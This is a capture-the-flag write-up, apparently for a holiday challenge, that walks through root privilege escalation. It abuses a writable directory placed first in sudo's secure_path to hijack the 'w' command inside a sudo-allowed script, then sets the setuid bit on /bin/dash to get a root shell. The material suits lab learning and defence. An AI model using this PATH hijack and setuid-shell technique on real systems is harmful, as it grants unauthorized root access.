<img src="../images/NeighborhoodWatchBanner.png" 
        alt="Orientation Banner" 
        style="display: block; margin: 0 auto" />
        
 <img src="../images/NeighborhoodWatch.png" 
        alt="Neighborhood Watch" 
        style="display: block; margin: 0 auto" />
        
 We're locked out of the firealarm system and need to find a way to access it.  Clicking on the fire alarm we get the following instructions:
 
  <img src="../images/NeighborhoodWatchInstructions.png" 
        alt="Challenge Instructions" 
        style="display: block; margin: 0 auto" />
        
Our challenge is to run the command /etc/firealarm/restore_firealarm with full access, or root privileges.  One of the first things to try when looking to elevate privileges is to see if we have any permissions to run commands as sudo. We can check if we're in the sudo group (which we're not) and look for specific commands we can run with elevated privleges with:
  
```
$ sudo -l
```

 <img src="../images/NeighborhoodWatchSudoL.png" 
        alt="sudo -l" 
        style="display: block; margin: 0 auto" />
        
Of note, this uses an absolute path, meaning we have to include the full path in order to run the command with elevated privileges. Relatedly, the sudo -l command shows us the order of the paths in which commands will be executed. In this case, when running a relative command (without the path) the system will first look in /usr/local/sbin for a relative command. If the command isn't found there, the system will look in /usr/local/bin, and so on. (This will be important later).  The sudo -l commmand tells us we can run the command /usr/local/bin/system_status.sh as root without a password simply by typing:

```
$ sudo /usr/local/bin/system_status.sh
```

<img src="../images/NeighborhoodWatchSystemStatus.png"
		alt="System Status"
		style="display: block; margin: 0 auto" />

The script displays diagnostic information about the system. Looking deeper into it:

```
#!/bin/bash
echo "=== Dosis Neighborhood Fire Alarm System Status ==="
echo "Fire alarm system monitoring active..."
echo ""
echo "System resources (for alarm monitoring):" 
free -h
echo -e "\nDisk usage (alarm logs and recordings):"
df -h
echo -e "\nActive fire department connections:"
w
echo -e "\nFire alarm monitoring processes:"
ps aux | grep -E "(alarm|fire|monitor|safety)" | head -5 || echo "No active fire monitoring processes detected"
echo ""
echo "🔥 Fire Safety Status: All systems operational"
echo "🚨 Emergency Response: Ready"
echo "📍 Coverage Area: Dosis Neighborhood (all sectors)"
```

We see that it is using relative commands. 

<img src="../images/NeighborhoodWatchWhichW.png"
		alt="Which w"
		style="display: block; margin: 0 auto" />
		
If we can write to a path that the system checks before /usr/bin, we can hijack the w command and when the script runs, our rogue w command will run as root.

The secure_path variable seems to be set twice; the second time it's set the first path the system checks for commands is /home/chiuser/bin.  As chiuser, we have write permissions over this folder so our plan should work.

<img src="../images/NeighborhoodWatchWritePrivilege.png"
		alt="Write Privlieges"
		style="display: block; margin: 0 auto" />
		
There are many things we can do to elevate our priveleges.  First, let's try adding the sticky bit to /bin/dash which will then allow us to open a shell as the owner (root).  We write a script in /home/chiuser/bin named w:

```
#!/bin/bash

echo "I am" $(whoami)
chmod +s /bin/dash
echo "Pwned"		
```
Then make sure to make it executable:

```
$ chmod +x /home/chiuser/bin/w
```

Next, we see that /bin/dash does not have the sticky bit already set and run our sudo command.  Finally, we check that /bin/dash now does have the sticky bit set, and open a shell as root:

<img src= "../images/NeighborhoodWatchPwned.png"
		alt="Pwned"
		style="display: block; margin: 0 auto" />

Unfortunately, although we are root and we get a message saying that the restoration is complete, we also get an error saying we can't connect to the URL and are still in lockout mode.

<img src= "../images/NeighborhoodWatchError.png"
		alt="Error"
		style="display: block; margin: 0 auto"/>
		
Rethinking our strategy, let's just run the command in our rogue w script.  This time we succeed in retoring the fire alarm system:

<img src="../images/NeighborhoodWatchSuccess.png"
		alt="Pwned"
		style="display: block; margin: 0 auto"/>
		
<h4 style="text-align: left;"><a href="ItsAllAboutDefang.md" style="text-decoration: none; color: red"</a><< It's All About Defang </h4><h4 style="text-align: right;"><a href="SantasGiftTrackingServicePortMystery.md" style="text-decoration: none; color: green"</a>Santa's Gift Tracking Service Port Mystery >></h4>